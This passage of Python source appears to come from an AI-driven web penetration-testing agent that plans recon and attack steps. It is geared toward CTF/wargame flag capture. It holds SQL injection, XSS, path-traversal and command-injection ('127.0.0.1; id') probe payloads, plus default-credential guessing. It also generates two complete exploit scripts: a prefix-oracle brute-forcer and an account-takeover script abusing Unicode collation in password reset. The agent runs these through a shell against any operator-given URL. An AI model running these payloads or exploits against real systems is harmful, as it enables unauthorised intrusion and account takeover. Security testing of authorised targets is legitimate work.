        _seclists = "/usr/share/seclists/Discovery/Web-Content/common.txt"
        _local = str(Path(__file__).resolve().parents[1] / ".tools" / "wordlists" / "common.txt")
        return _seclists if os.path.isfile(_seclists) else _local

    @staticmethod
    def _endpoint_priority(endpoint: str) -> tuple[int, int, str]:
        lowered = (endpoint or "").lower()
        score = 0
        if any(token in lowered for token in ("sqli", "ssti", "ssrf", "lfi", "command", "cmd", "redirect")):
            score += 7
        if any(token in lowered for token in ("login", "signin", "auth", "oauth", "session")):
            score += 6
        if any(token in lowered for token in ("graphql", "/api", "swagger", "openapi", "rpc")):
            score += 5
        if any(token in lowered for token in ("admin", "manage", "dashboard", "debug")):
            score += 4
        if any(token in lowered for token in ("upload", "import", "export", "callback", "redirect")):
            score += 4
        if any(token in lowered for token in ("search", "query", "filter", "id=")):
            score += 3
        if any(token in lowered for token in (".js", "/static/", "/assets/")):
            score += 2
        if lowered.endswith((".png", ".jpg", ".jpeg", ".gif", ".svg", ".woff", ".css")):
            score -= 3
        return (-score, len(lowered), endpoint)

    @staticmethod
    def _should_schedule_browser(
        observations: list[dict],
        scan_mode: str,
        tags: set[str],
    ) -> bool:
        if "browser" in tags:
            return True
        if scan_mode == "deep":
            return True
        obs_types = {str(item.get("type", "")) for item in observations}
        if "form" in obs_types or "auth_surface" in obs_types:
            return True
        endpoints = [str(item.get("value", "")).lower() for item in observations if str(item.get("type", "")) == "endpoint"]
        if any(value.endswith(".js") or "/login" in value or "/signin" in value for value in endpoints):
            return True
        return False

    @staticmethod
    def _field_names(form: dict[str, Any]) -> list[str]:
        return [str(field) for field in form.get("fields", []) if isinstance(field, str) and str(field).strip()]

    @staticmethod
    def _baseline_value_for_field(field: str) -> str:
        lowered = field.lower()
        if "pass" in lowered:
            return "admin"
        if any(token in lowered for token in ("user", "login", "email", "account")):
            return "admin"
        if lowered in {"id", "uid", "idx", "no", "num", "page"} or lowered.endswith("_id"):
            return "1"
        if any(token in lowered for token in ("url", "uri", "next", "redirect", "return", "callback")):
            return "http://127.0.0.1/"
        if any(token in lowered for token in ("file", "path", "page", "template")):
            return "index"
        if any(token in lowered for token in ("host", "ip", "domain")):
            return "127.0.0.1"
        return "sage"

    @classmethod
    def _form_payload_variants(
        cls,
        form: dict[str, Any],
        tags: set[str],
        instruction: str,
    ) -> list[tuple[str, dict[str, str]]]:
        fields = cls._field_names(form)
        if not fields:
            return []
        lowered_instruction = (instruction or "").lower()
        variants: list[tuple[str, dict[str, str]]] = []
        base = {field: cls._baseline_value_for_field(field) for field in fields}
        low_fields = {field.lower(): field for field in fields}
        username_field = next(
            (field for field in fields if any(token in field.lower() for token in ("user", "login", "email", "account"))),
            "",
        )
        password_field = next((field for field in fields if "pass" in field.lower()), "")

        if any("pass" in field.lower() for field in fields) and any(
            token in " ".join(low_fields) for token in ("user", "login", "email", "account")
        ):
            variants.append(("single default credential probe", dict(base)))
            if username_field and password_field:
                for username, password in (("guest", "guest"), ("test", "test"), ("user", "user")):
                    credential_probe = dict(base)
                    credential_probe[username_field] = username
                    credential_probe[password_field] = password
                    variants.append((f"default credential probe {username}/{password}", credential_probe))

        searchable = [field for field in fields if any(token in field.lower() for token in ("q", "query", "search", "keyword", "name", "title", "content", "comment", "msg"))]
        identifier = [field for field in fields if field.lower() in {"id", "uid", "idx", "no", "num"} or field.lower().endswith("_id")]
        fileish = [field for field in fields if any(token in field.lower() for token in ("file", "path", "page", "template", "view"))]
        urlish = [field for field in fields if any(token in field.lower() for token in ("url", "uri", "next", "redirect", "return", "callback", "host", "ip", "domain"))]
        commandish = [field for field in fields if any(token in field.lower() for token in ("cmd", "command", "host", "ip", "domain", "ping"))]

        if searchable:
            reflected = dict(base)
            reflected[searchable[0]] = "SAGE_REFLECT_7x7"
            variants.append(("reflection marker probe", reflected))
        if searchable or identifier or "sqli" in tags or "sql" in lowered_instruction:
            target_field = (identifier or searchable or fields)[0]
            payload = dict(base)
            payload[target_field] = "' OR '1'='1"
            variants.append(("SQL parser reachability probe", payload))
        if searchable or "xss" in tags:
            target_field = (searchable or fields)[0]
            payload = dict(base)
            payload[target_field] = "<svg/onload=alert(1)>"
            variants.append(("XSS reflection probe", payload))
        if fileish or "lfi" in lowered_instruction or "file" in lowered_instruction:
            target_field = (fileish or fields)[0]
            payload = dict(base)
            payload[target_field] = "../../../../etc/passwd"
            variants.append(("file read probe", payload))
        if urlish or "ssrf" in lowered_instruction or "redirect" in lowered_instruction:
            target_field = (urlish or fields)[0]
            payload = dict(base)
            payload[target_field] = "http://127.0.0.1:80/"
            variants.append(("SSRF/open-redirect probe", payload))
        if commandish or "command" in lowered_instruction or "rce" in lowered_instruction:
            target_field = (commandish or fields)[0]
            payload = dict(base)
            payload[target_field] = "127.0.0.1; id"
            variants.append(("command injection marker probe", payload))

        deduped: list[tuple[str, dict[str, str]]] = []
        seen: set[str] = set()
        for rationale, payload in variants:
            signature = json.dumps(payload, sort_keys=True, ensure_ascii=True)
            if signature in seen:
                continue
            seen.add(signature)
            deduped.append((rationale, payload))
        return deduped

    @classmethod
    def _query_payload_variants(
        cls,
        endpoint: str,
        tags: set[str],
        instruction: str,
    ) -> list[tuple[str, dict[str, str]]]:
        parsed = urlparse(endpoint)
        params = [key for key, _ in parse_qsl(parsed.query, keep_blank_values=True)]
        if not params:
            return []
        pseudo_form = {"fields": params}
        return cls._form_payload_variants(pseudo_form, tags=tags, instruction=instruction)

    @staticmethod
    def _repo_seed_queries() -> list[str]:
        return [
            "auth",
            "login",
            "jwt",
            "session",
            "token",
            "password",
            "secret",
            "exec",
            "subprocess",
            "system",
            "command",
            "sql",
            "deserialize",
        ]

    @staticmethod
    def _wargame_probe_paths() -> list[str]:
        return ["/flag.php", "/flag", "/flag.txt", "/admin.php"]

    @staticmethod
    def _extract_first_http_url(text: str) -> str:
        match = re.search(r"https?://[^\s\"'<>]+", str(text or ""))
        if not match:
            return ""
        return match.group(0).rstrip(".,);]")

    @staticmethod
    def _charset_from_source_expr(expr: str) -> str:
        tokens = [token.strip() for token in str(expr or "").split("+")]
        chars = ""
        for token in tokens:
            token = token.strip()
            if token == "string.ascii_lowercase":
                chars += string.ascii_lowercase
            elif token == "string.ascii_uppercase":
                chars += string.ascii_uppercase
            elif token == "string.ascii_letters":
                chars += string.ascii_letters
            elif token == "string.digits":
                chars += string.digits
            elif token.startswith(("'", '"')) and token.endswith(("'", '"')):
                try:
                    parsed = ast.literal_eval(token)
                except Exception:
                    parsed = ""
                if isinstance(parsed, str):
                    chars += parsed
        return "".join(dict.fromkeys(chars))

    @staticmethod
    def _detect_prefix_oracle_spec(text: str) -> dict[str, Any] | None:
        source = str(text or "")
        form_vars = {
            var: field
            for var, field in re.findall(
                r"(\w+)\s*=\s*request\.form\.get\(\s*['\"]([^'\"]+)['\"]",
                source,
            )
        }
        if not form_vars:
            return None

        prefix_match = re.search(
            r"\b(\w+)\s*\[\s*0\s*:\s*len\(\s*(\w+)\s*\)\s*\]\s*==\s*\2\b",
            source,
        )
        if not prefix_match:
            return None
        secret_var, prefix_var = prefix_match.groups()
        prefix_field = form_vars.get(prefix_var)
        if not prefix_field:
            return None

        full_match = re.search(rf"\b{re.escape(prefix_var)}\s*==\s*{re.escape(secret_var)}\b", source)
        if not full_match:
            return None

        password_var = ""
        int_var = ""
        for candidate_var, candidate_int in re.findall(r"\b(\w+)\s*==\s*str\(\s*(\w+)\s*\)", source):
            if candidate_var in form_vars:
                password_var = candidate_var
                int_var = candidate_int
                break
        password_field = form_vars.get(password_var)
        if not password_field or not int_var:
            return None

        range_match = re.search(rf"\b{re.escape(int_var)}\s*=\s*random\.randint\(\s*(\d+)\s*,\s*(\d+)\s*\)", source)
        if not range_match:
            return None
        int_min, int_max = int(range_match.group(1)), int(range_match.group(2))
        if int_min > int_max or int_max - int_min > 10000:
            return None

        append_match = re.search(
            rf"for\s+\w+\s+in\s+range\(\s*(\d+)\s*\):\s*{re.escape(secret_var)}\s*\+=\s*(?:str\()?random\.choice\((\w+)\)\)?",
            source,
            flags=re.DOTALL,
        )
        if not append_match:
            return None
        secret_length = int(append_match.group(1))
        charset_var = append_match.group(2)
        if secret_length <= 0 or secret_length > 12:
            return None

        charset = ""
        assignment = re.search(rf"\b{re.escape(charset_var)}\s*=\s*([^\n#]+)", source)
        if assignment:
            charset = AdaptivePlannerSelfCorrection._charset_from_source_expr(assignment.group(1).strip())
        if not charset or len(charset) > 128:
            return None

        return {
            "kind": "prefix_oracle",
            "prefix_field": prefix_field,
            "password_field": password_field,
            "charset": charset,
            "length": secret_length,
            "int_min": int_min,
            "int_max": int_max,
        }

    @staticmethod
    def _oracle_solver_script(web_target: str, spec: dict[str, Any]) -> str:
        return f"""import re
import string
import sys

import requests

url = {web_target!r}
prefix_field = {str(spec["prefix_field"])!r}
password_field = {str(spec["password_field"])!r}
chars = {str(spec["charset"])!r}
target_length = {int(spec["length"])!r}
password_min = {int(spec["int_min"])!r}
password_max = {int(spec["int_max"])!r}
candidate = ""
session = requests.Session()
print("[sage-poc] source-derived prefix oracle start")
for pos in range(target_length):
    for ch in chars:
        probe = candidate + ch
        response = session.post(url, data={{prefix_field: probe, password_field: str(password_min)}}, timeout=5)
        lowered = response.text.lower()
        if "good" in lowered or re.search(r"(?:dh|flag)\\{{[^}}]+\\}}", response.text, re.IGNORECASE):
            candidate = probe
            print(f"[sage-poc] prefix[{{pos}}]={{candidate}}")
            break
    else:
        print("[sage-poc] prefix search failed", file=sys.stderr)
        raise SystemExit(2)

for password in range(password_min, password_max + 1):
    response = session.post(url, data={{prefix_field: candidate, password_field: str(password)}}, timeout=5)
    match = re.search(r"(?:dh|flag)\\{{[^}}]+\\}}", response.text, re.IGNORECASE)
    if match:
        print(f"[sage-poc] {{prefix_field}}={{candidate}}")
        print(f"[sage-poc] {{password_field}}={{password}}")
        print(f"[sage-poc] flag={{match.group(0)}}")
        raise SystemExit(0)

print("[sage-poc] integer search failed", file=sys.stderr)
raise SystemExit(2)
"""

    def _oracle_solver_step(
        self,
        web_target: str,
        spec: dict[str, Any],
        planner_rationale: str,
    ) -> dict:
        script = self._oracle_solver_script(web_target, spec)
        return {
            "tool": "agent_shell",
            "target": web_target,
            "params": {
                "command": f"python3 -c {shlex.quote(script)}",
                "workdir": self._artifact_root(web_target),
                "sage_solver": str(spec.get("kind", "source_oracle")),
            },
            "time_based": True,
            "planner_source": "heuristic",
            "planner_rationale": planner_rationale,
        }

    @staticmethod
    def _source_oracle_solver_seen(completed: set[str], pending: set[str]) -> bool:
        haystack = "\n".join(str(item) for item in [*completed, *pending])
        return "sage_solver" in haystack or "source-derived prefix oracle" in haystack

    @staticmethod
    def _solver_seen(completed: set[str], pending: set[str], solver_kind: str) -> bool:
        haystack = "\n".join(str(item) for item in [*completed, *pending])
        return solver_kind in haystack

    @staticmethod
    def _detect_collation_reset_spec(text: str) -> dict[str, Any] | None:
        source = str(text or "")
        if not all(token in source for token in ["db_get_user_by_username", "db_create_reset_token", "inbox_post"]):
            return None
        if not re.search(r"users\s*=\s*\{", source) or "session[" not in source:
            return None
        if "password" not in source.lower() or "change-password" not in source:
            return None

        route_paths = re.findall(r"@app\.route\(\s*['\"]([^'\"]+)['\"]", source)
        signup_paths = [path for path in route_paths if "signup" in path.lower()]
        login_paths = [path for path in route_paths if "login" in path.lower()]
        mypage_paths = [path for path in route_paths if "mypage" in path.lower()]
        request_reset_paths = [
            path
            for path in route_paths
            if "request" in path.lower() and ("password" in path.lower() or "reset" in path.lower())
        ]
        if not signup_paths or len(login_paths) < 2 or len(mypage_paths) < 2 or not request_reset_paths:
            return None

        reset_match = re.search(r"@app\.route\(\s*['\"](/v2/change-password/<[^>]+>)['\"]", source)
        if not reset_match:
            reset_match = re.search(r"@app\.route\(\s*['\"]([^'\"]*change-password/<[^>]+>)['\"]", source)
        if not reset_match:
            return None

        confused_reset = re.search(
            r"db_create_reset_token\([\s\S]*?username\s*=\s*db_get_user_by_username\(\s*(\w+)\s*\)\s*\[[^\]]*username[^\]]*\]",
            source,
            flags=re.DOTALL,
        )
        if not confused_reset:
            return None
        input_var = confused_reset.group(1)
        if not re.search(rf"inbox_post\(\s*{re.escape(input_var)}\s*,", source):
            return None

        privileged = ""
        for pattern in [
            r"inbox_post\(\s*['\"]([^'\"]+)['\"]\s*,[^)]*readline",
            r"inbox_post\(\s*['\"]([^'\"]+)['\"]\s*,[^)]*(?:FLAG|flag)",
            r"['\"]([^'\"]*(?:admin|root)[^'\"]*)['\"]\s*:",
            r"INSERT\s+INTO\s+users\s*\([^)]*username[^)]*\)\s*VALUES\s*\(\s*['\"]([^'\"]+)['\"]",
        ]:
            match = re.search(pattern, source, flags=re.IGNORECASE | re.DOTALL)
            if match:
                privileged = match.group(1)
                break
        if not privileged or len(privileged) > 64:
            privileged = "admin"

        return {
            "kind": "collation_reset_confusion",
            "privileged_username": privileged,
            "v1_signup": signup_paths[0],
            "v1_login": login_paths[0],
            "v1_mypage": mypage_paths[0],
            "v2_request_reset": request_reset_paths[-1],
            "v2_login": login_paths[-1],
            "v2_mypage": mypage_paths[-1],
            "v2_change_prefix": reset_match.group(1).split("<", 1)[0],
        }

    @staticmethod
    def _collation_reset_solver_script(web_target: str, spec: dict[str, Any]) -> str:
        return f"""import random
import re
import string
import sys
from urllib.parse import urlparse

import requests

base = {web_target.rstrip('/')!r}
parsed_base = urlparse(base)
origin = f"{{parsed_base.scheme}}://{{parsed_base.netloc}}" if parsed_base.netloc else base.rstrip("/")
privileged = {str(spec["privileged_username"])!r}
v1_signup = {str(spec["v1_signup"])!r}
v1_login = {str(spec["v1_login"])!r}
v1_mypage = {str(spec["v1_mypage"])!r}
v2_request_reset = {str(spec["v2_request_reset"])!r}
v2_login = {str(spec["v2_login"])!r}
v2_mypage = {str(spec["v2_mypage"])!r}
v2_change_prefix = {str(spec["v2_change_prefix"])!r}

folds = {{
    "a": ["á", "à", "â", "ä", "ã", "å", "ā", "ă", "ą"],
    "c": ["ç", "ć", "č"],
    "e": ["é", "è", "ê", "ë", "ē", "ĕ", "ė", "ę", "ě"],
    "i": ["í", "ì", "î", "ï", "ī", "ĭ", "į"],
    "n": ["ñ", "ń"],
    "o": ["ó", "ò", "ô", "ö", "õ", "ø", "ō", "ŏ", "ő"],
    "s": ["ś", "š", "ş"],
    "u": ["ú", "ù", "û", "ü", "ū", "ŭ", "ů", "ű", "ų"],
    "y": ["ý", "ÿ"],
    "z": ["ź", "ž", "ż"],
}}

def url(path):
    if path.startswith("/"):
        return origin + path
    return origin + "/" + path

def variants(name):
    seen = set()
    for idx, ch in enumerate(name):
        for repl in folds.get(ch.lower(), []):
            candidate = name[:idx] + repl + name[idx + 1:]
            if candidate != name and candidate not in seen:
                seen.add(candidate)
                yield candidate
    chars = list(name)
    for first_idx, first in enumerate(chars):
        for first_repl in folds.get(first.lower(), [])[:3]:
            for second_idx in range(first_idx + 1, len(chars)):
                for second_repl in folds.get(chars[second_idx].lower(), [])[:2]:
                    candidate = name[:first_idx] + first_repl + name[first_idx + 1:second_idx] + second_repl + name[second_idx + 1:]
                    if candidate != name and candidate not in seen:
                        seen.add(candidate)
                        yield candidate

def extract_reset_path(html):
    pattern = re.escape(v2_change_prefix) + r"[A-Za-z0-9_-]+"
    paths = re.findall(pattern, html)
    return paths[-1] if paths else ""

print("[sage-poc] source-derived collation reset-confusion start")
for alias in variants(privileged):
    password = "SagePw" + "".join(random.choice(string.ascii_letters + string.digits) for _ in range(14))
    new_password = "SageNew" + "".join(random.choice(string.ascii_letters + string.digits) for _ in range(18))
    session = requests.Session()
    try:
        print(f"[sage-poc] trying_alias={{alias}}")
        session.post(url(v1_signup), data={{"username": alias, "password": password}}, allow_redirects=True, timeout=8)
        login = session.post(url(v1_login), data={{"username": alias, "password": password}}, allow_redirects=True, timeout=8)
        if "Invalid username or password" in login.text:
            continue
        session.post(url(v2_request_reset), data={{"username": alias}}, allow_redirects=False, timeout=8)
        inbox = session.get(url(v1_mypage), timeout=8).text
        reset_path = extract_reset_path(inbox)
        if not reset_path:
            continue
        session.post(url(reset_path), data={{"new_password": new_password, "confirm_password": new_password}}, allow_redirects=False, timeout=8)
        admin = requests.Session()
        admin_login = admin.post(url(v2_login), data={{"username": privileged, "password": new_password}}, allow_redirects=True, timeout=8)
        if "Invalid username or password" in admin_login.text:
            continue
        page = admin.get(url(v2_mypage), timeout=8).text
    except requests.RequestException:
        continue
    match = re.search(r"(?:DH|flag)\\{{[^}}\\s<]+\\}}", page, re.IGNORECASE)
    if match:
        print(f"[sage-poc] alias={{alias}}")
        print(f"[sage-poc] username={{privileged}}")
        print(f"[sage-poc] password={{new_password}}")
        print(f"[sage-poc] flag={{match.group(0)}}")
        raise SystemExit(0)

print("[sage-poc] collation reset-confusion exploit failed", file=sys.stderr)
raise SystemExit(2)
"""

    def _collation_reset_solver_step(
        self,
        web_target: str,
        spec: dict[str, Any],
        planner_rationale: str,
    ) -> dict:
        script = self._collation_reset_solver_script(web_target, spec)
        return {
            "tool": "agent_shell",
            "target": web_target,
            "params": {
                "command": f"python3 -c {shlex.quote(script)}",
                "workdir": self._artifact_root(web_target),
                "sage_solver": str(spec.get("kind", "source_collation_reset")),
            },
            "time_based": True,
            "planner_source": "heuristic",
            "planner_rationale": planner_rationale,
        }

    def bootstrap_plan(
        self,
        target: str,
        scenario: str = "default",
        scan_mode: str = "balanced",
        instruction: str = "",
        profile: str = "safe",
        force: bool = False,
        kg: Any | None = None,
    ) -> list[dict]:
        target_spec = detect_target_spec(target)
        if target_spec.kind == "file":
            file_target = Path(target_spec.normalized)
            repo_target = str(file_target.parent.resolve())
            file_command = f"printf '===== PRIORITY FILE: %s =====\\n' {shlex.quote(str(file_target))}; sed -n '1,240p' {shlex.quote(str(file_target))}"
            plan = [
                {
                    "tool": "agent_shell",
                    "target": repo_target,
                    "params": {"command": file_command, "workdir": repo_target},
                    "time_based": True,
                    "planner_source": "bootstrap",
                    "planner_rationale": "read the operator-provided file before any web or repository reconnaissance",
                },
                {"tool": "repo_index", "target": repo_target, "params": {}, "time_based": True},
            ]
            for query in self._repo_seed_queries():
                plan.append({"tool": "symbol_search", "target": repo_target, "params": {"query": query}, "time_based": True})
            return plan
        if target_spec.kind == "repo":
            repo_target = target_spec.normalized
            scenario_key = (scenario or "default").strip().lower()
            scenarios = load_scenarios_manifest().get("scenarios", {})
            scenario_steps = scenarios.get(scenario_key, {}).get("steps", [])
            if scenario_key in {"default", "auto", "adaptive"}:
                plan = [{"tool": "repo_index", "target": repo_target, "params": {}, "time_based": True}]
                plan.append(
                    self._repo_recursive_dump_step(
                        repo_root=repo_target,
                        rationale="read the full repository contents before targeted symbol analysis",
                    )
                )
                for query in self._repo_seed_queries():
                    plan.append(
                        {
                            "tool": "symbol_search",
                            "target": repo_target,
                            "params": {"query": query},
                            "time_based": True,
                        }
                    )
                llm_seed = self._llm_repo_next_steps(
                    target=repo_target,
                    step={"tool": "bootstrap", "target": repo_target},
                    result={"exit_code": 0},
                    observations=[],
                    completed_tools=set(),
                    pending_tools={
                        "repo_index",
                        *{f"symbol_search:{query}" for query in self._repo_seed_queries()},
                    },
                    profile=profile,
                    instruction=instruction,
                    force=force,
                    kg=kg,
                )
                plan.extend(llm_seed)
                return plan
            if scenario_steps:
                plan: list[dict] = []
                for step in scenario_steps:
                    tool = str(step.get("tool", "")).strip()
                    params = step.get("params", {})
                    params = params if isinstance(params, dict) else {}
                    if tool:
                        plan.append({"tool": tool, "target": repo_target, "params": params, "time_based": True})
                        if tool == "repo_index":
                            plan.append(
                                self._repo_recursive_dump_step(
                                    repo_root=repo_target,
                                    rationale="read the full repository contents before targeted symbol analysis",
                                )
                            )
                if plan:
                    return plan
        host, web_target, _ = self._normalize_targets(target)
        is_local = host in {"localhost", "127.0.0.1", "::1"}
        scenario_key = (scenario or "default").strip().lower()
        scan_mode = (scan_mode or "balanced").strip().lower()
        tags = self._instruction_tags(instruction)

        scenarios = load_scenarios_manifest().get("scenarios", {})
        scenario_steps = scenarios.get(scenario_key, {}).get("steps", [])
        plan: list[dict] = []

        # default/auto/adaptive: start with minimal reconnaissance and let follow-up
        # tools be selected dynamically based on observations.
        if scenario_key in {"default", "auto", "adaptive"}:
            focused_recon = "focused" in tags or (profile == "exploit" and self._has_explicit_port(web_target))
            if not focused_recon and not is_local and "." in host:
                plan.append({"tool": "subfinder", "target": host, "params": {}})
            if not focused_recon and not is_local:
                plan.append({"tool": "naabu", "target": host, "params": {}, "time_based": True})
            plan.append({"tool": "httpx", "target": web_target, "params": {}, "time_based": True})
            plan.append({"tool": "http_request", "target": web_target, "params": {"method": "GET", "url": web_target}, "time_based": True})
            if "wargame" in tags:
                for path in self._wargame_probe_paths():
                    plan.append(
                        {
                            "tool": "http_request",
                            "target": web_target,
                            "params": {"method": "GET", "path": path},
                            "time_based": True,
                        }
                    )
            if scan_mode == "deep" or "browser" in tags:
                plan.append({"tool": "browser_visit", "target": web_target, "params": {"path": "/"}, "time_based": True})
            if scan_mode == "deep":
                plan.append({"tool": "whatweb", "target": web_target, "params": {}, "time_based": True})
                plan.append({"tool": "katana", "target": web_target, "params": {}, "time_based": True})
            if "tls" in tags:
                plan.append({"tool": "testssl", "target": host, "params": {}, "time_based": True})
            if "api" in tags:
                plan.append({"tool": "inql", "target": web_target, "params": {}, "time_based": True})
            if "mcp" in tags:
                plan.append(self._render_mcp_probe_step(web_target))
            if "discovery" in tags and scan_mode != "quick":
                plan.append({"tool": "ffuf", "target": web_target, "params": {"wordlist": self._default_wordlist()}, "time_based": True})
            if "xss" in tags:
                plan.append({"tool": "dalfox", "target": web_target, "params": {}, "time_based": True})
            if "sqli" in tags and scan_mode in {"balanced", "deep"}:
                plan.append({"tool": "sqlmap", "target": web_target, "params": {}, "time_based": True})

            # Agentic bootstrap: ask model for additional context-aware first moves.
            llm_seed = self._llm_agent_next_steps(
                target=target,
                step={"tool": "bootstrap", "target": target},
                result={"exit_code": 0},
                observations=[],
                completed_tools=set(),
                pending_tools={str(item.get("tool")) for item in plan if item.get("tool")},
                profile=profile,
                scan_mode=scan_mode,
                instruction=instruction,
                force=force,
                kg=kg,
            )
            plan.extend(llm_seed)
            return plan

        if scenario_steps:
            for step in scenario_steps:
                tool = step.get("tool")
                if tool == "subfinder":
                    if not is_local and "." in host:
                        plan.append({"tool": "subfinder", "target": host, "params": {}})
                    continue
                if tool == "naabu":
                    plan.append({"tool": "naabu", "target": host, "params": {}})
                elif tool in {"testssl"}:
                    plan.append({"tool": tool, "target": host, "params": {}})
                elif tool in {"ffuf"}:
                    plan.append({"tool": "ffuf", "target": web_target, "params": {"wordlist": self._default_wordlist()}, "time_based": True})
                elif tool == "mcp_probe":
                    plan.append(self._render_mcp_probe_step(web_target))
                else:
                    plan.append({"tool": tool, "target": web_target, "params": {}, "time_based": True})
        else:
            # Unknown scenario key: fallback to adaptive default behavior.
            if not is_local and "." in host:
                plan.append({"tool": "subfinder", "target": host, "params": {}})
            if not is_local:
                plan.append({"tool": "naabu", "target": host, "params": {}, "time_based": True})
            plan.append({"tool": "httpx", "target": web_target, "params": {}, "time_based": True})

        return plan

    def ingest_result(self, step: dict, result: dict) -> list[dict]:
        observations = list(result.get("observations", []) or [])
        stdout = str(result.get("stdout", "") or "")
        flag_match = re.search(r"\b(?:DH|flag)\{[^}\s]{1,240}\}", stdout, flags=re.IGNORECASE)
        if flag_match:
            observations.append({"type": "secret", "value": flag_match.group(0), "confidence": 0.99})
            observations.append({"type": "vuln", "value": "flag_like_secret_disclosed", "confidence": 0.99})
        proof_values = re.findall(r"\[sage-poc\]\s+([A-Za-z_][A-Za-z0-9_-]*)=([^\s<]+)", stdout)
        credential_values = [
            f"{key}={value}"
            for key, value in proof_values
            if key.lower() not in {"flag", "secret", "token"} and not re.search(r"\{[^}]+\}", value)
        ]
        if credential_values:
            observations.append(
                {
                    "type": "credential",
                    "value": " ".join(credential_values[:4]),
                    "confidence": 0.99,
                }
            )
        oracle_spec = self._detect_prefix_oracle_spec(stdout)
        if oracle_spec:
            observations.append(
                {
                    "type": "source_hint",
                    "value": (
                        "prefix_oracle:"
                        f" field={oracle_spec['prefix_field']}"
                        f" length={oracle_spec['length']}"
                        f" int_field={oracle_spec['password_field']}"
                        f" range={oracle_spec['int_min']}-{oracle_spec['int_max']}"
                    ),
                    "confidence": 0.98,
                }
            )
        collation_spec = self._detect_collation_reset_spec(stdout)
        if collation_spec:
            observations.append(
                {
                    "type": "source_hint",
                    "value": (
                        "collation_reset_confusion:"
                        f" privileged={collation_spec['privileged_username']}"
                        f" reset={collation_spec['v2_request_reset']}"
                    ),
                    "confidence": 0.98,
                }
            )
        return observations

    def self_correct(
        self,
        step: dict,
        result: dict,
        observations: list[dict] | None = None,
        profile: str = "safe",
        completed_tools: set[str] | None = None,
        pending_tools: set[str] | None = None,
        scan_mode: str = "balanced",
        instruction: str = "",
        force: bool = False,
        kg: Any | None = None,
    ) -> list[dict]:
        tool = step.get("tool", "")
        exit_code = int(result.get("exit_code", 0))
        completed = completed_tools or set()
        pending = pending_tools or set()
        observations = observations or []
        step_target_spec = detect_target_spec(str(step.get("target", "")))
        if step_target_spec.kind == "repo":
            next_steps: list[dict] = []
            stdout = str(result.get("stdout", "") or "")
            tags = self._instruction_tags(instruction)
            oracle_spec = self._detect_prefix_oracle_spec(stdout)
            collation_spec = self._detect_collation_reset_spec(stdout)
            if (
                exit_code == 0
                and profile == "exploit"
                and ("wargame" in tags or "flag" in tags)
                and oracle_spec
                and not self._source_oracle_solver_seen(completed, pending)
            ):
                web_target = self._extract_first_http_url(instruction)
                if web_target:
                    next_steps.append(
                        self._oracle_solver_step(
                            web_target=web_target,
                            spec=oracle_spec,
                            planner_rationale="execute source-derived prefix-oracle flag capture PoC",
                        )
                    )
            if (
                exit_code == 0
                and profile == "exploit"
                and ("wargame" in tags or "flag" in tags)
                and collation_spec
                and not self._solver_seen(completed, pending, "collation_reset_confusion")
            ):
                web_target = self._extract_first_http_url(instruction)
                if web_target:
                    next_steps.append(
                        self._collation_reset_solver_step(
                            web_target=web_target,
                            spec=collation_spec,
                            planner_rationale="execute source-derived DB collation reset-confusion flag capture PoC",
                        )
                    )

            def _push_repo(query: str) -> None:
                signature = json.dumps({"tool": "symbol_search", "target": step_target_spec.normalized, "query": query}, sort_keys=True, ensure_ascii=True)
                pending_signature = f"symbol_search:{signature}"
                if pending_signature in pending:
                    return
                next_steps.append(
                    {
                        "tool": "symbol_search",
                        "target": step_target_spec.normalized,
                        "params": {"query": query},
                        "time_based": True,
                        "planner_source": "heuristic",
                        "planner_rationale": f"repo follow-up after {tool} exit={exit_code}",
                    }
                )
                pending.add(pending_signature)

            if exit_code == 0 and tool == "repo_index":
                for query in self._repo_seed_queries():
                    _push_repo(query)
                next_steps.extend(
                    self._repo_content_followups(
                        repo_root=step_target_spec.normalized,
                        observations=observations,
                        exit_code=exit_code,
                        tool=tool,
                    )
                )
            if exit_code == 0 and tool == "symbol_search":
                next_steps.extend(
                    self._repo_content_followups(
                        repo_root=step_target_spec.normalized,
                        observations=observations,
                        exit_code=exit_code,
                        tool=tool,
                    )
                )
            llm_repo_steps = self._llm_repo_next_steps(
                target=step_target_spec.normalized,
                step=step,
                result=result,
                observations=observations,
                completed_tools=completed,
                pending_tools=pending,
                profile=profile,
                instruction=instruction,
                force=force,
                kg=kg,
            )
            if llm_repo_steps:
                return llm_repo_steps
            return next_steps
        host, web_target, _ = self._normalize_targets(str(step.get("target", "")))
        parsed_web_target = urlparse(web_target)
        if parsed_web_target.scheme and parsed_web_target.netloc:
            web_target = f"{parsed_web_target.scheme}://{parsed_web_target.netloc}/"
        scan_mode = (scan_mode or "balanced").strip().lower()
        tags = self._instruction_tags(instruction)
        obs_types = {str(item.get("type", "")) for item in observations}
        obs_values = {str(item.get("value", "")) for item in observations}
        http_budget_limit = 5 if profile == "exploit" or scan_mode == "deep" or "wargame" in tags else 3
        active_validation = profile in {"normal", "exploit"} or scan_mode == "deep" or bool(tags & {"wargame", "xss", "sqli"})
        kg_findings = []
        if kg and hasattr(kg, "summary"):
            try:
                kg_findings = list((kg.summary() or {}).get("top_findings", []) or [])
            except Exception:
                kg_findings = []
        kg_values_by_type: dict[str, list[str]] = {}
        for item in kg_findings:
            item_type = str(item.get("type", "") or "")
            item_value = str(item.get("value", "") or "")
            if item_type and item_value:
                kg_values_by_type.setdefault(item_type, []).append(item_value)

        def _same_origin(value: str) -> bool:
            endpoint_host, _, _ = self._normalize_targets(value)
            return endpoint_host == host

        def _interesting_rank(endpoint: str) -> tuple[int, str]:
            priority, _, raw = self._endpoint_priority(endpoint)
            return (priority, raw)

        def _endpoint_followups(next_steps: list[dict], endpoints: list[str], limit: int = 2) -> None:
            same_origin = [endpoint for endpoint in endpoints if endpoint and _same_origin(endpoint)]
            deduped: list[str] = []
            seen: set[str] = set()
            for endpoint in sorted(same_origin, key=_interesting_rank):
                canonical = self._canonical_endpoint(endpoint)
                if canonical in seen:
                    continue
                seen.add(canonical)
                lowered = endpoint.lower()
                if lowered.endswith((".png", ".jpg", ".jpeg", ".gif", ".svg", ".woff", ".css")):
                    continue
                deduped.append(endpoint)
            for endpoint in deduped[:limit]:
                _push_http(
                    next_steps,
                    endpoint,
                    {"method": "GET", "url": endpoint},
                )

        def _endpoint_validation_followups(next_steps: list[dict], endpoints: list[str], forms: list[dict[str, Any]], limit: int = 2) -> None:
            scheduled = 0
            for endpoint in sorted(endpoints, key=_interesting_rank):
                if scheduled >= limit:
                    break
                lowered = endpoint.lower()
                if "graphql" in lowered:
                    _push_http(
                        next_steps,
                        endpoint,
                        {
                            "method": "POST",
                            "url": endpoint,
                            "headers": {"Content-Type": "application/json"},
